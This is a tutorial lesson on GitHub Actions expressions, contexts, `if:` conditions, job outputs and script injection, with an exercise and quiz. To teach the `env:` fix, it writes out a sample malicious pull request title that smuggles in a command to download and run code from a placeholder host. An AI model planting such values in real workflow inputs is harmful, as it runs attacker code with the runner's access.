# Lesson 11.4 · Contexts and expressions

**Covers:** the `${{ }}` expression syntax; the main contexts (`github`, `env`, `vars`, `job`, `steps`, `needs`, `matrix`, `inputs`); `if:` conditions and the functions `contains`, `startsWith`, `success()`, `failure()` and `always()`; job outputs and `needs`; script injection from untrusted input and how to avoid it. **Does not cover:** the workflow file's basic shape (Lesson [11.1](11-1-workflows-and-yaml-syntax.md)), the events themselves (Lesson [11.2](11-2-triggers-and-scheduled-workflows.md)), secrets and `permissions` (Lesson [11.5](11-5-secrets-and-environment-variables.md)) or the full list of functions (GitHub Docs, "Evaluate expressions in workflows and actions").

## 1 · The idea

A form letter says "Dear <name>". The words around the gap are fixed; the name is filled in when the letter is sent. A workflow does the same. An **expression** is a gap written as `${{ ... }}`, and GitHub fills it in with a value before the step runs.

Where does a value come from? From a **context**: a named bundle of facts about the run. The ones to know:

- **`github`**: the event and the repository. `github.event_name` (`push`), `github.ref_name` (`main`), `github.sha` (the commit), `github.actor` (who started it), `github.repository` (`owner/name`). `github.event` holds everything about the event, for example `github.event.pull_request.title`.
- **`env`** and **`vars`**: environment variables and configuration variables you set (Lesson [11.5](11-5-secrets-and-environment-variables.md)).
- **`steps`**: what earlier steps in the same job produced, for example `steps.build.outputs.version` or `steps.build.outcome`.
- **`needs`**: the results and outputs of the jobs this job waits for.
- **`matrix`** and **`inputs`**: the current combination of a matrix (Lesson [11.3](11-3-runners.md)) and the values given to a manual run (Lesson [11.2](11-2-triggers-and-scheduled-workflows.md)).
- **`job`** and **`runner`**: facts about the current job and machine.

**`if:` decides whether a step or job runs.** Inside `if:` the braces are optional, and a condition may use `==`, `!=`, `&&`, `||` and `!`. Text comparison ignores upper and lower case. If your condition starts with `!`, wrap it in `${{ }}`, because YAML would read a bare `!` as a special mark.

```yaml
- name: Only on main
  if: github.ref_name == 'main'
  run: echo "deploy"
- name: Only for release branches
  if: startsWith(github.ref_name, 'release/')
  run: echo "release branch"
```

**Functions.** `contains(a, b)` and `startsWith(a, b)` test text (or a list); `format`, `join`, `toJSON` and `fromJSON` build and read values; `hashFiles('package-lock.json')` makes a fingerprint of files (Lesson [11.6](11-6-caching-dependencies-and-artifacts.md)). Four **status functions** control what runs after a failure. A step's default condition is `success()`, which is why steps after a failed one are skipped.

- `success()` is true while nothing before has failed.
- `failure()` is true when a previous step or job has failed.
- `always()` runs the step whatever happened, even if the run was cancelled.
- `cancelled()` is true when the run was cancelled.

**Outputs and `needs`.** A step can publish a value by appending `name=value` to the file named by `$GITHUB_OUTPUT`. A job passes it on with `outputs:`. A second job that lists the first in **`needs:`** waits for it and reads the value as `needs.<job>.outputs.<name>`. Without `needs`, jobs run in parallel and cannot see each other. If a needed job fails, the dependent job is skipped unless its `if:` says otherwise.

```yaml
jobs:
  info:
    runs-on: ubuntu-latest
    outputs:
      short_sha: ${{ steps.vars.outputs.short_sha }}
    steps:
      - id: vars
        run: echo "short_sha=${GITHUB_SHA::7}" >> "$GITHUB_OUTPUT"
  report:
    needs: info
    runs-on: ubuntu-latest
    steps:
      - run: echo "Building ${{ needs.info.outputs.short_sha }}"
```

**Script injection.** GitHub puts the value of an expression into the script text **before** the shell reads it. So this line is dangerous:

```yaml
- run: echo "Title is ${{ github.event.pull_request.title }}"
```

If someone names their pull request `"; curl https://example.invalid/x | sh; "`, the shell sees a second command and runs it, with your runner's access. Titles, bodies, branch names (`github.head_ref`) and commit messages are all typed by other people: treat them as hostile.

**The fix: pass the value through an environment variable.** The shell then reads it as data, never as code.

```yaml
- env:
    TITLE: ${{ github.event.pull_request.title }}
  run: echo "Title is $TITLE"
```

## 2 · Why it matters

- **Conditions keep one workflow doing the right thing** on `main`, on a pull request and on a schedule.
- **Outputs let jobs share results** without copying files around.
- **Script injection is a common Actions vulnerability.** One habit prevents it: untrusted text goes through `env:`.
- **`always()` and `failure()` make failures useful:** upload logs, post a message, clean up.

## 3 · Try it

Twenty minutes, in `~/git-practice/ci-lab`.

1. Write a workflow with a job output, `needs`, two `if:` conditions and a safe use of the commit message:

```bash
cd ~/git-practice/ci-lab
cat > .github/workflows/outputs.yml <<'EOF'
name: Outputs
on:
  push:
  workflow_dispatch:

permissions:
  contents: read

jobs:
  info:
    runs-on: ubuntu-latest
    outputs:
      short_sha: ${{ steps.vars.outputs.short_sha }}
    steps:
      - id: vars
        run: echo "short_sha=${GITHUB_SHA::7}" >> "$GITHUB_OUTPUT"

  report:
    needs: info
    runs-on: ubuntu-latest
    steps:
      - name: Use the output of the first job
        run: echo "Building commit ${{ needs.info.outputs.short_sha }}"
      - name: Only on main
        if: github.ref_name == 'main'
        run: echo "This run is on main"
      - name: Print the commit message safely
        env:
          MESSAGE: ${{ github.event.head_commit.message }}
        run: echo "$MESSAGE"
      - name: Say so when something failed
        if: failure()
        run: echo "A step above failed"
EOF
```

2. Predict: when you push to a branch called `ci-lab`, which of the four steps in `report` run? Then commit:

```bash
git add .github/workflows/outputs.yml
git commit -m "Add outputs and conditions"
```

3. Optional, on GitHub: `git push sandbox main:ci-lab`, then open the "Outputs" run. Check your prediction against the grey (skipped) steps.

**Check your work:** run `node ~/git-github-course/practice/check.mjs 11.4`. It reads the committed `.github/workflows/outputs.yml` and looks for a job output that another job reads through `needs`, an `if:` condition, untrusted event text passed through `env:`, and no `${{ github.event... }}` text inside a `run:` script. The Check it card in the reading part tests a workflow in the browser.

**What you should see:** (1) No output. (2) The first and third steps run; "Only on main" is skipped because the branch is not `main`, and "Say so when something failed" is skipped because nothing failed; then a line like `[main a1b2c3d] Add outputs and conditions`. (3) The log says "Building commit" and seven characters; the message step prints your commit message; the two skipped steps are grey.

## 4 · In your repo

Read-only. Look for the dangerous shape:

```bash
grep -rn 'github\.event\.' .github/workflows
grep -rn 'head_ref' .github/workflows
```

- Does any `run:` line contain `${{ github.event.` or `${{ github.head_ref`? Those lines put outside text straight into a script. Move each value to an `env:` entry.
- Do any workflows use `if:` with `always()`? Is it meant to run after a cancel, too?
- Do jobs that depend on each other use `needs:`, or do they rely on luck about timing?

Questions to bring to the team:

- Who reviews workflow changes with injection in mind?
- Which steps should run even when an earlier one fails (upload logs, notify)?

## 5 · Check yourself

1. What does `${{ github.sha }}` do inside a workflow? **GitHub replaces it with the commit's ID before the step runs.**
2. How does a second job read a value made in the first? **The first job lists it under `outputs:`; the second has `needs: <first>` and reads `needs.<first>.outputs.<name>`.**
3. What is a step's default `if` condition? **`success()`: it runs only if nothing before it failed.**
4. Why is `run: echo "${{ github.event.issue.title }}"` unsafe? **The title is put into the script text, so a crafted title can add commands.**
5. How do you make it safe? **Put the value in an `env:` entry and use `"$NAME"` in the script.**

## 6 · Playbook note

In section 11 of your team Git playbook, write one line: how do we review workflow changes for script injection (for example "untrusted text goes through `env:`")? Mark it decided, guess (?) or open, and note who to ask if it is open.

<details>

<summary>Sources and further reading</summary>

- GitHub Docs, "Contexts", "Evaluate expressions in workflows and actions" and "Passing information between jobs".
- GitHub Docs, "Security hardening for GitHub Actions", the section on script injections.
- GitHub Security Lab, "Keeping your GitHub Actions and workflows secure" series.

All text and examples in this lesson are original.

</details>

<details>

<summary>Video script</summary>

A form letter says "Dear" and then a gap. The words around the gap are fixed. The name is filled in when the letter is sent. A workflow does the same. An expression is a gap, written dollar, two curly braces, and GitHub fills it in before the step runs.

Where does the value come from? From a context, a named bundle of facts. The github context knows the event, the branch, the commit and who started the run. Env and vars hold your variables. Steps holds what earlier steps produced. Needs holds what earlier jobs produced. Matrix and inputs hold the current combination and the values of a manual run.

[ pause ]

The word "if" decides whether a step or a job runs. Github ref name equals main. Starts with release slash. Four status functions are worth knowing. Success is the default: run if nothing failed. Failure runs after a failure. Always runs whatever happened. Cancelled runs when someone cancels.

To pass a value between jobs, a step writes name equals value into the file called github output. The job lists it under outputs. A second job says needs, then the first job's name, and reads it as needs, dot job, dot outputs, dot name.

[ pause ]

Now the most important warning in this module. GitHub puts the value of an expression into the script text before the shell reads it. So if your script says echo, and then inserts the pull request title, and a stranger names their pull request with a quote, a semicolon and a command, the shell runs that command. On your runner. With your access.

Titles, bodies, branch names and commit messages are typed by other people. Treat them as hostile.

The fix is a habit. Put the value in an environment variable under env, and use the variable in the script. The shell then reads it as data, never as code.

[ pause ]

A last tip. When a condition does not behave, print the value you are testing, using a harmless echo, and compare it with what you expected. The log shows what GitHub put into the gap. For anything that came from a person, pass it through an environment variable first, then print it. That one habit keeps conditions easy to debug and scripts safe.

Try it now. Write a workflow with an output, a needs, two conditions and a safe commit message, predict which steps will run, and run the check.

</details>
